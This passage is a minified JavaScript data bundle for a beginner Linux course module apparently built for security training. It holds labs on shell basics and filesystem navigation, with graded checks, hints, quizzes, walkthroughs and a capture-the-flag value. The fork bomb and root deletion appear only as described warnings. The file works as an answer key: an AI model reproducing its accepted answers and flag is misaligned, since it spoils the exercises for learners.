import"./chunk.73S35ZUP.js";var o={id:"02-linux-101",number:2,title:"Linux 101",tagline:"From your first command to finding an intruder in the logs.",skills:["Terminal","Files","Text processing","Permissions","Processes","Scripting","Networking commands"],summary:"Most of the internet runs on Linux, and most security tools do too. These labs cover the commands you will use every day, and end with a break-in to investigate.",qc:[20,18,18,14,9,8,5],rabbits:[{id:"sl",title:"All aboard",story:"sl is what happens when you type ls too fast. It has been punishing typos since 1993, and Ctrl+C was never meant to work.",clue:"Type ls, badly.",raised:!0,link:["The original","https://github.com/mtoyoda/sl"],clueHtml:"Type ls, badly."},{id:"cowsay",title:"The cow has spoken",story:"cowsay does nothing useful and is installed on servers all over the world. Try fortune | cowsay for wisdom on demand.",clue:"Let farm animals speak for you.",raised:!0,link:["More about cowsay","https://en.wikipedia.org/wiki/Cowsay"],clueHtml:"Let farm animals speak for you."},{id:"fortune",title:"Fortune favours the shell",story:"Unix has shipped a fortune cookie program since the 1970s. Someone always thinks a server should be a little fun.",clue:"Ask the server to tell your future.",raised:!0,clueHtml:"Ask the server to tell your future."},{id:"cmatrix",title:"There is no spoon",story:"It looks like hacking, so films love it. Real security work looks more like reading log files, which you now know how to do.",clue:"Make the screen rain.",raised:!0,link:["About that code","https://en.wikipedia.org/wiki/Matrix_digital_rain"],clueHtml:"Make the screen rain."},{id:"sandwich",title:"Okay.",story:"You asked nicely, with sudo. This one is a tribute to the most quoted comic in computing.",clue:"Order lunch as root.",raised:!0,link:["The comic","https://xkcd.com/149/"],clueHtml:"Order lunch as root."},{id:"forkbomb",title:"A dozen characters of trouble",story:"That line defines a function called : which starts two copies of itself, forever. Limits on how many processes one user may run are what stop it. Never run it on a real computer.",clue:"A dozen symbols that look like a row of faces.",raised:!0,link:["How it works","https://en.wikipedia.org/wiki/Fork_bomb"],clueHtml:"A dozen symbols that look like a row of faces."},{id:"rmroot",title:"The command everyone warns you about",story:"On a modern Linux, rm refuses to delete / unless you add a long extra option. That option exists because people kept finding out the hard way.",clue:"Do the one thing you must never do as root.",raised:!0,clueHtml:"Do the one thing you must never do as root."}],labs:[{schema_version:1,id:"01-meet-the-shell",title:"Meet the shell",summary:"Your first commands, how to get help for any command, and the keys that make you fast.",track:"core",difficulty:"beginner",estimated_minutes:20,tags:["linux","shell","terminal","man"],objectives:["Run commands and read their output","Find help without leaving the terminal","Use history and tab completion"],standards:{mitre_attack:["T1059.004","T1033","T1082"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"]},checks:[{id:"who",title:"Ask the computer who you are",detail:"Type `whoami` and press Enter.",type:"simulated_state",condition:"ran(whoami)",see:{t:"What is a shell?",id:"s-what-is-a-shell"},near:[{k:"cmd",re:"^who am i",fl:"i",html:"Almost. As a command it is one word: <code>whoami</code>."},{k:"cmd",re:"^WHOAMI",fl:"",html:"Capital letters matter here. Type it in small letters."},{k:"cmd",re:"^who$",fl:"",html:"That lists everybody who is logged in. For yourself, type <code>whoami</code>."}],hints:["Read the command aloud as a question: &quot;Who am I?&quot;","Click in the black window so that the cursor blinks. Then type the question as one word, in small letters.","Type <code>whoami</code> and press Enter. The answer is <strong>learner</strong>, the account you are using."],learnHtml:"The <strong>terminal</strong> is a window where you type <strong>commands</strong>. Type one word, press Enter, and the computer answers on the next line. That is all there is to it. Click inside the black window first.",answer:{cmds:["whoami"]},titleHtml:"Ask the computer who you are",detailHtml:"Type <code>whoami</code> and press Enter."},{id:"host",title:"What is this computer called?",detail:"The command is `hostname`.",type:"answer_submitted",prompt:"Host name",accept:["files01"],see:{t:"Reading the prompt",id:"s-reading-the-prompt"},near:[{k:"ans",v:"learner",html:"That is your user name. The computer&#39;s name comes after the @."}],hints:["&quot;Host&quot; is an old word for a computer on a network.","Type <code>hostname</code>, or look at the prompt: the name is between the @ and the colon.","It is <strong>files01</strong>. When you work on many servers, always check this first."],learnHtml:"Every computer on a network has a name. The prompt shows it as well: the word between <code>@</code> and <code>:</code>.",answer:{v:"files01"},titleHtml:"What is this computer called?",detailHtml:"The command is <code>hostname</code>."},{id:"up",title:"How many days has it been running?",detail:"Try `uptime`.",type:"answer_submitted",prompt:"Days",accept:["41","41 days"],see:{t:"Commands in this lab",id:"s-commands-in-this-lab"},near:[{k:"ans",v:"6",html:"Those are the hours. The days come right after the word &quot;up&quot;."},{k:"ans",v:"9",html:"That is the time of day. The number you want comes right after the word &quot;up&quot;."}],hints:["Run <code>uptime</code> and find the word &quot;up&quot;.","The line looks like this: time, &quot;up&quot;, days, hours, users, load. You want the number right after &quot;up&quot;.","It has been up for <strong>41</strong> days."],learnHtml:"Servers often run for weeks without a restart. <code>uptime</code> prints the time now, then how long the computer has been on, then how busy it is.",answer:{v:"41"},titleHtml:"How many days has it been running?",detailHtml:"Try <code>uptime</code>."},{id:"cal",title:"Which weekday is 25 December 2026?",detail:"`cal` takes a month and a year.",type:"answer_submitted",prompt:"Weekday",accept:["Friday","Fri"],see:{t:"Shape of a command",id:"s-shape-of-a-command"},near:[{k:"cmd",re:"^cal$",fl:"",html:"That is this month. Add the month and the year: <code>cal 12 2026</code>."},{k:"ans",v:"Thursday",html:"One column off. The first column is Sunday."},{k:"ans",v:"Saturday",html:"One column off. The first column is Sunday."}],hints:["<code>cal</code> alone shows this month. Give it the month and the year you want.","Type <code>cal 12 2026</code>. Find 25, then go straight up to the name of the day. The first column is Sunday.","The 25th is in the column Fr, so it is a <strong>Friday</strong>."],learnHtml:"Words after a command are its <strong>arguments</strong>: they say what to work on. <code>cal 3 2027</code> shows March 2027. The columns start with Sunday.",answer:{v:"Friday"},titleHtml:"Which weekday is 25 December 2026?",detailHtml:"<code>cal</code> takes a month and a year."},{id:"echo",title:"Make the computer say your name",type:"simulated_state",condition:"typed(/^echo\\s+\\S/)",see:{t:"Shape of a command",id:"s-shape-of-a-command"},near:[{k:"cmd",re:"^say ",fl:"",html:"The command is called <code>echo</code>, not <code>say</code>."}],hints:["<code>echo</code> prints back whatever stands behind it.","For example, <code>echo good morning</code> prints &quot;good morning&quot;.","Type <code>echo</code> and your name, such as <code>echo Mira</code>, and press Enter."],learnHtml:"<code>echo</code> simply repeats its arguments. It looks useless today. Later you will use it to write files and to see what a script is doing.",answer:{cmds:["echo good morning"]},titleHtml:"Make the computer say your name"},{id:"man",title:"Read the manual for `ls`. Which option sorts by size?",detail:"Type `man ls`. Scroll with the arrow keys or Space, search with `/`, leave with `q`.",type:"answer_submitted",prompt:"Option",accept:["-S","S","ls -S"],exact_case:!0,see:{t:"Getting help",id:"s-getting-help"},near:[{k:"ans",v:"-s",html:"Capital letters matter. Look again at the line that says &quot;largest first&quot;."},{k:"ans",v:"-h",html:"That one makes sizes easier to read. Look for &quot;largest first&quot;."},{k:"ans",v:"-t",html:"That one sorts by time. Look for &quot;largest first&quot;."}],hints:["You are looking for a word like &quot;largest&quot; in the list of options.","Type <code>man ls</code>. Inside the manual, type <code>/largest</code> and press Enter to jump there. Press <code>q</code> to leave.","The option is <strong>-S</strong>, with a capital S. A small s means something else."],learnHtml:"Nobody remembers every option. <code>man</code> opens the <strong>manual</strong> for a command. Move with the arrow keys, type <code>/</code> and a word to search, and press <code>q</code> to leave.",answer:{v:"-S"},titleHtml:"Read the manual for <code>ls</code>. Which option sorts by size?",detailHtml:"Type <code>man ls</code>. Scroll with the arrow keys or Space, search with <code>/</code>, leave with <code>q</code>."},{id:"apr",title:"You need a checksum, but do not know the command. Search the manuals",type:"simulated_state",condition:"ran(apropos) || typed(/^man -k/)",see:{t:"Getting help",id:"s-getting-help"},near:[{k:"cmd",re:"^apropos$",fl:"",html:"Add the word you are looking for: <code>apropos checksum</code>."},{k:"cmd",re:"^man checksum",fl:"",html:"<code>man</code> needs the exact name of a command. To search, use <code>apropos checksum</code>."}],hints:["Which command searches all manuals at once? It is named after the French &quot;à propos&quot;, meaning &quot;about&quot;.","Type <code>apropos</code> and one word that describes what you need.","Type <code>apropos checksum</code>. You get three commands that make checksums. <code>man -k checksum</code> does the same."],learnHtml:"Often you know what you want, but not what it is called. <code>apropos</code> searches the short description of every manual for a word.",answer:{cmds:["apropos checksum"]},titleHtml:"You need a checksum, but do not know the command. Search the manuals"},{id:"tab",title:"Read welcome.txt without typing the whole name",detail:"Type `cat wel`, then press Tab.",type:"simulated_state",condition:"tab && read(/home/learner/welcome.txt)",see:{t:"Keys worth learning today",id:"s-keys-worth-learning-today"},near:[{k:"cmd",re:"^cat welcome\\.txt$",fl:"",html:"That works. Now try it again, but let the Tab key finish the name after <code>cat wel</code>."},{k:"cmd",re:"^cat wel$",fl:"",html:"You pressed Enter. Type <code>cat wel</code> again and press the Tab key instead."}],hints:["You only need the first few letters. The Tab key is on the left of the keyboard, above Caps Lock.","Type <code>cat wel</code> but do not press Enter. Press Tab, and the rest appears.","<code>cat wel</code>, Tab, Enter. If nothing happens after Tab, press it again: it shows you the choices."],learnHtml:"Tab finishes names for you. Type the first letters, press Tab, and the shell fills in the rest. It is faster and prevents typing mistakes. <code>cat</code> prints a file.",answer:{steps:["<code>cat wel</code>, Tab, Enter.","If nothing happens after Tab, press it again: it shows you the choices."]},titleHtml:"Read welcome.txt without typing the whole name",detailHtml:"Type <code>cat wel</code>, then press Tab."},{id:"hist",title:"Bring back an old command with the up arrow and run it",type:"simulated_state",condition:"history-arrow",see:{t:"Keys worth learning today",id:"s-keys-worth-learning-today"},near:[],hints:["Look at the arrow keys.","Press the up arrow once, and the last command appears again. Press it more often to go further back.","Press the up arrow until you see a command you like, then press Enter."],learnHtml:"The shell remembers what you typed. The up arrow steps back through it, and the down arrow steps forward again.",answer:{steps:["Press the up arrow until you see a command you like, then press Enter."]},titleHtml:"Bring back an old command with the up arrow and run it"},{id:"stop",title:"Run `yes`, then stop it",type:"simulated_state",condition:"tried(/^yes/) && ctrlc",see:{t:"Keys worth learning today",id:"s-keys-worth-learning-today"},near:[],hints:["<code>yes</code> prints the letter y forever. It was made to answer questions automatically.","Type <code>yes</code> and press Enter. Then hold the Ctrl key and press C.","<code>yes</code>, Enter, then Ctrl+C. You see <code>^C</code>, and the prompt comes back. This works for almost every program."],learnHtml:"Some programs never end by themselves. Ctrl+C asks the running program to stop. It is the most useful key combination in this course.",answer:{steps:["<code>yes</code>, Enter, then Ctrl+C.","You see <code>^C</code>, and the prompt comes back.","This works for almost every program."]},titleHtml:"Run <code>yes</code>, then stop it"},{id:"list",title:"List everything you typed, then clear the screen",detail:"`history`, then `clear` or Ctrl+L.",type:"simulated_state",condition:"ran(history) && (ran(clear) || ctrll)",see:{t:"Commands in this lab",id:"s-commands-in-this-lab"},near:[{k:"if",cond:"ran(history)",html:"Good. Now clear the screen with <code>clear</code> or Ctrl+L."},{k:"if",cond:"ran(clear) && !ran(history)",html:"The screen is clear. Now type <code>history</code>, and clear it once more."}],hints:["Two commands. The names are what you would expect.","First show the list of old commands, then clean the screen.","Type <code>history</code>, press Enter, then type <code>clear</code>, or press Ctrl+L."],learnHtml:"<code>history</code> lists every command you typed, with numbers. Attackers read this list too, so never type a password as part of a command.",answer:{cmds:["history","clear"]},titleHtml:"List everything you typed, then clear the screen",detailHtml:"<code>history</code>, then <code>clear</code> or Ctrl+L."}],flags:[],quiz:[{id:"q1",prompt:"In `ls -l /etc`, what is `-l`?",options:["An argument naming what to work on","The prompt","The command","An option that changes how the command works"],correct:3,explanation:"Command first, then options, then arguments.",promptHtml:"In <code>ls -l /etc</code>, what is <code>-l</code>?",optionsHtml:["An argument naming what to work on","The prompt","The command","An option that changes how the command works"],explHtml:"Command first, then options, then arguments."},{id:"q2",prompt:"What does the $ at the end of the prompt mean?",options:["Commands cost money","You are a normal user. Root usually gets a hash sign","The shell is busy","The last command failed"],correct:1,explanation:"When you see a hash sign you are root and nothing will ask if you are sure.",promptHtml:"What does the $ at the end of the prompt mean?",optionsHtml:["Commands cost money","You are a normal user. Root usually gets a hash sign","The shell is busy","The last command failed"],explHtml:"When you see a hash sign you are root and nothing will ask if you are sure."},{id:"q3",prompt:"A program has frozen your terminal. What do you press first?",options:["The power button","Escape","Ctrl+Alt+Delete","Ctrl+C"],correct:3,explanation:"Ctrl+C sends the interrupt signal to the program in the foreground.",promptHtml:"A program has frozen your terminal. What do you press first?",optionsHtml:["The power button","Escape","Ctrl+Alt+Delete","Ctrl+C"],explHtml:"Ctrl+C sends the interrupt signal to the program in the foreground."},{id:"q4",prompt:"Why do attackers read a user's shell history?",options:["For fun","It may hold passwords, server names and paths that were typed on the command line","To slow the computer down","They cannot"],correct:1,explanation:"Never type a password as part of a command. It is saved to the history file.",promptHtml:"Why do attackers read a user&#39;s shell history?",optionsHtml:["For fun","It may hold passwords, server names and paths that were typed on the command line","To slow the computer down","They cannot"],explHtml:"Never type a password as part of a command. It is saved to the history file."}],groups:[{title:"Your first commands",checks:["who","host","up","cal","echo"]},{title:"Find help",checks:["man","apr"]},{title:"Get faster",checks:["tab","hist","stop","list"]}],walk:`<ol>
<li><code>whoami</code>, then <code>hostname</code>: files01.</li>
<li><code>uptime</code>: up 41 days.</li>
<li><code>cal 12 2026</code>: the 25th is a Friday.</li>
<li><code>echo hello</code>.</li>
<li><code>man ls</code>: the option is <code>-S</code>. Press <code>q</code>.</li>
<li><code>apropos checksum</code>.</li>
<li>Type <code>cat wel</code>, press Tab, press Enter.</li>
<li>Press the up arrow, then Enter.</li>
<li><code>yes</code>, then Ctrl+C.</li>
<li><code>history</code>, then <code>clear</code>.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to read a prompt and build a command</li>
<li>Where to find help for any command</li>
<li>The keys that save the most time</li>
</ul>
<h2 id="s-what-is-a-shell">What is a shell?</h2>
<p>The <strong>terminal</strong> is the window. The <strong>shell</strong> is the program inside it that reads what you type, starts other programs and shows you what they say. On most Linux systems that shell is <strong>bash</strong>.</p>
<p>It looks old. It is still the fastest way to tell a computer exactly what you want, and it works the same on a server on the other side of the world.</p>
<h2 id="s-reading-the-prompt">Reading the prompt</h2>
<p><code>learner@files01:~$</code> tells you four things: who you are, which computer you are on, which folder you are in (<code>~</code> means your home), and that you are a normal user (<code>$</code>). Root gets <code>#</code>.</p>
<h2 id="s-shape-of-a-command">Shape of a command</h2>
<p><code>command  options  arguments</code></p>
<p><code>ls -l /etc</code> runs <code>ls</code>, with the option <code>-l</code> (long listing), on the argument <code>/etc</code>. Short options can be joined: <code>ls -l -a</code> is the same as <code>ls -la</code>. Long ones use two dashes: <code>ls --all</code>.</p>
<h2 id="s-commands-in-this-lab">Commands in this lab</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>whoami</code></td>
<td>Prints your user name</td>
</tr>
<tr>
<td><code>hostname</code></td>
<td>Prints the computer&#39;s name</td>
</tr>
<tr>
<td><code>uname -a</code></td>
<td>Prints the kernel version and more</td>
</tr>
<tr>
<td><code>uptime</code></td>
<td>How long it has been running, and how busy it is</td>
</tr>
<tr>
<td><code>date</code>, <code>cal</code></td>
<td>The time, and a calendar</td>
</tr>
<tr>
<td><code>echo</code></td>
<td>Prints its arguments</td>
</tr>
<tr>
<td><code>history</code></td>
<td>Everything you typed</td>
</tr>
<tr>
<td><code>clear</code></td>
<td>Empties the screen</td>
</tr>
<tr>
<td><code>exit</code></td>
<td>Leaves the shell</td>
</tr>
</tbody></table></div>
<h2 id="s-getting-help">Getting help</h2>
<ul>
<li><code>man ls</code> opens the full manual. <code>q</code> leaves, <code>/word</code> searches, <code>n</code> jumps to the next match.</li>
<li><code>ls --help</code> prints a short version.</li>
<li><code>whatis ls</code> gives one line.</li>
<li><code>apropos copy</code> searches all manuals when you do not know the name.</li>
<li><code>type cd</code> tells you whether something is a program or part of the shell itself.</li>
</ul>
<h2 id="s-keys-worth-learning-today">Keys worth learning today</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Key</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Tab</code></td>
<td>Completes a name. Twice shows the choices</td>
</tr>
<tr>
<td><code>↑</code> <code>↓</code></td>
<td>Older and newer commands</td>
</tr>
<tr>
<td><code>Ctrl+C</code></td>
<td>Stops the running program</td>
</tr>
<tr>
<td><code>Ctrl+L</code></td>
<td>Clears the screen</td>
</tr>
<tr>
<td><code>Ctrl+A</code>, <code>Ctrl+E</code></td>
<td>Start and end of the line</td>
</tr>
<tr>
<td><code>Ctrl+U</code>, <code>Ctrl+K</code></td>
<td>Cut everything before or after the cursor</td>
</tr>
<tr>
<td><code>Ctrl+R</code></td>
<td>Search your history</td>
</tr>
<tr>
<td><code>!!</code></td>
<td>The last command, as in <code>sudo !!</code></td>
</tr>
</tbody></table></div>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/bash/manual/" target="_blank" rel="noopener noreferrer">GNU Bash manual</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"elevendays",title:"The eleven missing days",story:"In September 1752, Britain and its colonies changed calendars. People went to bed on the 2nd and woke up on the 14th. Your terminal still remembers.",clue:"Look at the calendar for September 1752.",when:"typed(/^cal .*1752/)",link:["Why they vanished","https://en.wikipedia.org/wiki/Calendar_(New_Style)_Act_1750"],clueHtml:"Look at the calendar for September 1752."},{id:"eliza",title:"Pleased to meet you",story:"The shell does not do small talk, but computers have tried. In 1966 a program called ELIZA answered people like a therapist, using simple tricks. Some users felt that it really understood them.",clue:"Say hello to the shell. Be polite.",when:"tried(/^(hello|hi|hey|please|thanks|thank|good (morning|evening))\\b/i)",link:["Meet ELIZA","https://en.wikipedia.org/wiki/ELIZA"],clueHtml:"Say hello to the shell. Be polite."}]},{schema_version:1,id:"02-finding-your-way",title:"Finding your way around",summary:"One big tree of folders. Learn to move through it, list it properly and spot what is hidden.",track:"core",difficulty:"beginner",estimated_minutes:20,tags:["linux","filesystem","navigation"],objectives:["Move with absolute and relative paths","List files by size and date and hidden status","Know what the main folders are for"],standards:{mitre_attack:["T1083","T1564.001"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],files:[{path:"/home/learner/.attic/letter.txt",content:`You looked where most people do not.
Names that start with a dot are left out of a normal listing.

SHELLSCHOOL{dots_hide_names}
`,age:3},{path:"/home/learner/.attic/old-keys.txt",content:`Nothing here any more.
`,age:3}]},checks:[{id:"pwd",title:"Ask which folder you are in",detail:"`pwd` stands for print working directory.",type:"simulated_state",condition:"ran(pwd)",see:{t:"One tree",id:"s-one-tree"},near:[],hints:["The three letters stand for &quot;print working directory&quot;.","&quot;Directory&quot; is just another word for folder.","Type <code>pwd</code>. The answer is <code>/home/learner</code>, which is your home."],learnHtml:"You are always inside some <strong>folder</strong>, and commands work there unless you say otherwise. <code>pwd</code> prints the full path of that folder.",answer:{cmds:["pwd"]},titleHtml:"Ask which folder you are in",detailHtml:"<code>pwd</code> stands for print working directory."},{id:"root",title:"Go to the top of the tree and list it",type:"simulated_state",condition:"listed(/) || typed(/^ls.* \\/$/)",see:{t:"One tree",id:"s-one-tree"},near:[{k:"cmd",re:"^cd root",fl:"",html:"<code>root</code> is the name of a user. The top of the tree is just a slash: <code>cd /</code>."},{k:"cmd",re:"^cd \\/$",fl:"",html:"You are at the top. Now type <code>ls</code> to see what is there."},{k:"cmd",re:"^cd \\\\",fl:"",html:"Linux uses the forward slash: <code>cd /</code>."}],hints:["It takes two commands: go there, then look.","<code>cd</code> goes to a folder. The name of the top folder is a single slash.","Type <code>cd /</code>, then <code>ls</code>. You see folders such as etc, home, usr and var."],learnHtml:"Linux has no drive letters. Everything hangs from one folder at the top, called <code>/</code>. <code>cd</code> changes folder and <code>ls</code> lists what is in it.",answer:{cmds:["cd /","ls"]},titleHtml:"Go to the top of the tree and list it"},{id:"abs",title:"Go to `/var/log` using its full path",type:"simulated_state",condition:"typed(/^cd \\/var\\/log\\/?$/)",see:{t:"Paths",id:"s-paths"},near:[{k:"cmd",re:"^cd var\\/log",fl:"",html:"That works only from the top, because it has no slash in front. Type the full path: <code>cd /var/log</code>."},{k:"cmd",re:"^cd log",fl:"",html:"Use the full path this time, starting with a slash."}],hints:["<code>cd</code> again, but this time with the full path.","Start with a slash, then write each folder with a slash in between. For example <code>cd /etc/ssh</code>.","Type <code>cd /var/log</code>. Your prompt changes to show where you are."],learnHtml:"A path that starts with <code>/</code> is <strong>absolute</strong>: it begins at the top and works from anywhere. For example, <code>/etc/ssh</code> is the folder ssh inside etc.",answer:{cmds:["cd /var/log"]},titleHtml:"Go to <code>/var/log</code> using its full path"},{id:"big",title:"Which is the largest file in this folder?",detail:"Combine three options of `ls`: long, human sizes, sort by size.",type:"answer_submitted",prompt:"File name",accept:["auth.log"],see:{t:"Reading ls -l",id:"s-reading-ls-l"},near:[{k:"cmd",re:"^ls -l$",fl:"",html:"Good start. Add <code>h</code> for readable sizes and a capital <code>S</code> to sort by size."},{k:"ans",v:"nginx",html:"That is a folder. Which file is at the top of the list?"},{k:"ans",v:"syslog",html:"That is second. The largest one is at the top of <code>ls -lhS</code>."}],hints:["Make sure you are in /var/log. Then list it so that the largest comes first.","Three options together: <code>-l</code> for details, <code>-h</code> for readable sizes, <code>-S</code> for sorting by size. They can be joined.","Type <code>ls -lhS</code>. The first line is <strong>auth.log</strong>, with 85K."],learnHtml:"<code>ls -l</code> adds details to each name. With <code>-h</code> the sizes are easy to read, and with <code>-S</code> the largest comes first. Options can be joined, like <code>ls -lt</code>.",answer:{v:"auth.log"},titleHtml:"Which is the largest file in this folder?",detailHtml:"Combine three options of <code>ls</code>: long, human sizes, sort by size."},{id:"rel",title:"Go up two folders in one step",type:"simulated_state",condition:"typed(/^cd \\.\\.\\/\\.\\.\\/?$/)",see:{t:"Paths",id:"s-paths"},near:[{k:"cmd",re:"^cd \\.\\.$",fl:"",html:"That went up one. Go back into /var/log and do both steps in one command."},{k:"cmd",re:"^cd \\/$",fl:"",html:"You arrived, but with the full path. Go back to /var/log and use two dots."}],hints:["From /var/log, one step up is /var, and two steps up is /.","<code>..</code> is one step up. Put a slash between two of them.","Go to /var/log if you are not there. Then type <code>cd ../..</code>"],learnHtml:"<code>..</code> means the folder above. You can join steps with slashes, so <code>../..</code> goes up two at once.",answer:{cmds:["cd /var/log","cd ../.."]},titleHtml:"Go up two folders in one step"},{id:"dash",title:"Jump back to where you were",type:"simulated_state",condition:"typed(/^cd -$/)",see:{t:"Paths",id:"s-paths"},near:[{k:"cmd",re:"^cd-",fl:"",html:"Put a space between <code>cd</code> and the dash."}],hints:["There is a short way back to the last folder, with a single character.","It is <code>cd</code>, a space and a minus sign. It also prints where you land.","Type <code>cd -</code>"],learnHtml:"When you work in two places, <code>cd -</code> jumps back to the previous one. Use it again and you are back where you started.",answer:{cmds:["cd -"]},titleHtml:"Jump back to where you were"},{id:"home",title:"Go home in the fewest keys",type:"simulated_state",condition:"typed(/^cd( ~\\/?)?$/)",see:{t:"Paths",id:"s-paths"},near:[{k:"cmd",re:"^cd \\/home\\/learner",fl:"",html:"Right place, long way. Try <code>cd</code> with nothing after it."},{k:"cmd",re:"^cd \\/home\\/?$",fl:"",html:"That folder holds everybody&#39;s homes. Yours is one step further. Try just <code>cd</code>."}],hints:["What happens if you do not tell <code>cd</code> where to go?","It takes you home. No name needed.","Type <code>cd</code> and press Enter. Two letters."],learnHtml:"Your own files live in your <strong>home folder</strong>. It has a short name, <code>~</code>. And <code>cd</code> with nothing after it always goes there.",answer:{cmds:["cd"]},titleHtml:"Go home in the fewest keys"},{id:"hid",title:"Your home has a hidden folder. Find it and read the letter inside",type:"flag_submitted",flag_id:"flag-1",see:{t:"Reading ls -l",id:"s-reading-ls-l"},near:[{k:"cmd",re:"^ls$",fl:"",html:"A plain <code>ls</code> leaves out names that start with a dot. Add <code>-a</code>."},{k:"cmd",re:"^cd \\.attic",fl:"",html:"You are inside. Now <code>ls</code>, then read the letter with <code>cat</code>."},{k:"cmd",re:"^cat .*old-keys",fl:"",html:"Not that one. Read letter.txt."}],hints:["A normal <code>ls</code> does not show everything. Which option shows names that start with a dot?","Type <code>ls -a</code> in your home. You see a folder that was not there before. Look inside it.","<code>ls -a</code> shows <strong>.attic</strong>. Type <code>cat .attic/letter.txt</code> and copy the last line."],learnHtml:"Names that start with a dot are left out of a normal listing. That keeps settings out of your way, and it is also an easy place to hide things. The option <code>-a</code> shows all of them.",answer:{v:"SHELLSCHOOL{dots_hide_names}"},titleHtml:"Your home has a hidden folder. Find it and read the letter inside"},{id:"tree",title:"How many files are there under `/srv`, counting all folders?",type:"answer_submitted",prompt:"Files",accept:["5","five"],see:{t:"Commands",id:"s-commands"},near:[{k:"ans",v:"4",html:"That is the number of folders. The files come second on that line."},{k:"ans",v:"9",html:"You added folders and files together. Only the files count."}],hints:["There is a command that draws folders like a family tree.","Type <code>tree</code> and the folder you want to see. The totals are on the last line.","<code>tree /srv</code> ends with &quot;4 directories, 5 files&quot;. So the answer is <strong>5</strong>."],learnHtml:"<code>tree</code> draws a folder with everything below it, and counts at the end. The last line gives folders first, then files.",answer:{v:"5"},titleHtml:"How many files are there under <code>/srv</code>, counting all folders?"},{id:"stack",title:"Visit `/etc` with `pushd`, then come back with `popd`",type:"simulated_state",condition:"typed(/^pushd /) && ran(popd)",see:{t:"Commands",id:"s-commands"},near:[{k:"cmd",re:"^pushd",fl:"",html:"You are in /etc. Now type <code>popd</code> to come back."},{k:"cmd",re:"^cd \\/etc",fl:"",html:"That moved you, but nothing was remembered. Use <code>pushd /etc</code>."}],hints:["These are like <code>cd</code>, but they remember where you were.","<code>pushd</code> goes somewhere and saves the old place. <code>popd</code> takes no folder: it knows where to go.","Type <code>pushd /etc</code>, then <code>popd</code>."],learnHtml:"<code>pushd</code> goes to a folder and remembers where you came from. <code>popd</code> takes you back. It helps when you want to visit several places and return in order.",answer:{cmds:["pushd /etc","popd"]},titleHtml:"Visit <code>/etc</code> with <code>pushd</code>, then come back with <code>popd</code>"},{id:"hier",title:"Which top-level folder holds system-wide settings?",type:"answer_submitted",prompt:"Folder",accept:["/etc","etc","/etc/"],see:{t:"One tree",id:"s-one-tree"},near:[{k:"ans",v:"/usr",html:"That one holds installed programs. Settings live somewhere else."},{k:"ans",v:"/var",html:"That one holds data that changes, like logs. Settings live somewhere else."}],hints:["You went there a moment ago with pushd.","Its name sounds like &quot;et cetera&quot;. Nearly every program keeps its settings there.","It is <strong>/etc</strong>."],learnHtml:"Every Linux system uses the same main folders, so knowledge from one server works on the next. You were just in the one for settings.",answer:{v:"/etc"},titleHtml:"Which top-level folder holds system-wide settings?"}],flags:[{id:"flag-1",value:"SHELLSCHOOL{dots_hide_names}",points:100,awarded_for:"Finding a hidden folder"}],quiz:[{id:"q1",prompt:"You are in /home/learner. Where does `cd ../priya` take you?",options:["/priya","Nowhere","/home/priya","/home/learner/priya"],correct:2,explanation:"Up one to /home and then down into priya.",promptHtml:"You are in /home/learner. Where does <code>cd ../priya</code> take you?",optionsHtml:["/priya","Nowhere","/home/priya","/home/learner/priya"],explHtml:"Up one to /home and then down into priya."},{id:"q2",prompt:"What makes /var/log an absolute path?",options:["It is a folder","It has no spaces","It is long","It starts with a slash"],correct:3,explanation:"An absolute path starts at the top of the tree and works from anywhere.",promptHtml:"What makes /var/log an absolute path?",optionsHtml:["It is a folder","It has no spaces","It is long","It starts with a slash"],explHtml:"An absolute path starts at the top of the tree and works from anywhere."},{id:"q3",prompt:"Is a file whose name starts with a dot protected?",options:["Yes, nobody can read it","No, it is only left out of normal listings","Yes, only root can see it","It is encrypted"],correct:1,explanation:"Hidden is not protected. Attackers use dot names because people forget to look.",promptHtml:"Is a file whose name starts with a dot protected?",optionsHtml:["Yes, nobody can read it","No, it is only left out of normal listings","Yes, only root can see it","It is encrypted"],explHtml:"Hidden is not protected. Attackers use dot names because people forget to look."},{id:"q4",prompt:"Where would you look first for log files?",options:["/var/log","/home","/bin","/dev"],correct:0,explanation:"/var holds data that changes while the system runs, and logs are the best example.",promptHtml:"Where would you look first for log files?",optionsHtml:["/var/log","/home","/bin","/dev"],explHtml:"/var holds data that changes while the system runs, and logs are the best example."}],groups:[{title:"Look around",checks:["pwd","root","abs","big"]},{title:"Move quickly",checks:["rel","dash","home"]},{title:"Find what is hidden",checks:["hid","tree","stack","hier"]}],walk:`<ol>
<li><code>pwd</code></li>
<li><code>cd /</code>, then <code>ls</code></li>
<li><code>cd /var/log</code>, then <code>ls -lhS</code>: auth.log is the largest.</li>
<li><code>cd ../..</code></li>
<li><code>cd -</code></li>
<li><code>cd</code></li>
<li><code>ls -a</code>, then <code>cat .attic/letter.txt</code></li>
<li><code>tree /srv</code>: 5 files.</li>
<li><code>pushd /etc</code>, then <code>popd</code></li>
<li>The settings live in <code>/etc</code>.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How Linux arranges everything in one tree</li>
<li>How to move and look around quickly</li>
<li>What a listing is really telling you</li>
</ul>
<h2 id="s-one-tree">One tree</h2>
<p>There are no drive letters. Everything hangs from one folder called <strong>root</strong>, written <code>/</code>. Other disks are attached somewhere inside the tree.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Folder</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td><code>/etc</code></td>
<td>Settings for the whole system</td>
</tr>
<tr>
<td><code>/home</code></td>
<td>A folder for each person</td>
</tr>
<tr>
<td><code>/root</code></td>
<td>The home of the root user</td>
</tr>
<tr>
<td><code>/var</code></td>
<td>Data that changes: logs, caches, queues</td>
</tr>
<tr>
<td><code>/usr</code></td>
<td>Installed programs and libraries</td>
</tr>
<tr>
<td><code>/bin</code>, <code>/sbin</code></td>
